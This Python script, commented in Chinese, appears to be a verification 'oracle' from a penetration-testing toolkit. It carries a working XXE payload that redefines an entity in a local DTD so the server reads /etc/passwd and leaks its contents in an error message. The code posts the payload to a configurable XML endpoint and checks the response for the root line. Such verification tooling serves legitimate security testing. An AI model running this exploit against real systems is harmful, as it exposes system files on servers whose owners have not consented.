"""Oracle：XXE 复用本地 DTD 读文件（报错回显）。

ctx:
  url          XML 接口
  marker       期望出现的文件标志，默认 root:x:0:0
  dtd_path     本地 DTD，默认 /usr/share/yelp/dtd/docbookx.dtd
  entity       被重定义的实体名，默认 ISOamso
  content_type 默认 application/xml
  proxy        可选
"""
from __future__ import annotations

import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
from _common import http, parse_args, write_out  # noqa: E402

TEMPLATE = """<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE message [
<!ENTITY % local_dtd SYSTEM "file://{dtd}">
<!ENTITY % {entity} '
<!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
<!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>">
&#x25;eval;
&#x25;error;
'>
%local_dtd;
]>
<stockCheck><productId>1</productId><storeId>1</storeId></stockCheck>"""


def verify(ctx: dict) -> dict:
    url = ctx["url"]
    marker = ctx.get("marker", "root:x:0:0")
    payload = TEMPLATE.format(dtd=ctx.get("dtd_path", "/usr/share/yelp/dtd/docbookx.dtd"),
                              entity=ctx.get("entity", "ISOamso"))
    r = http(url, "POST", {"Content-Type": ctx.get("content_type", "application/xml")},
             payload, proxy=ctx.get("proxy"))
    ok = marker in r["text"]
    detail = (f"响应含 {marker}（状态 {r['status']}）" if ok
              else f"响应未含 {marker}（状态 {r['status']}，长度 {len(r['text'])}）")
    return {"ok": ok, "detail": detail, "request": r["raw_request"], "response": r["raw_response"]}


if __name__ == "__main__":
    data, out = parse_args()
    write_out(out, **verify(data.get("ctx", {})))
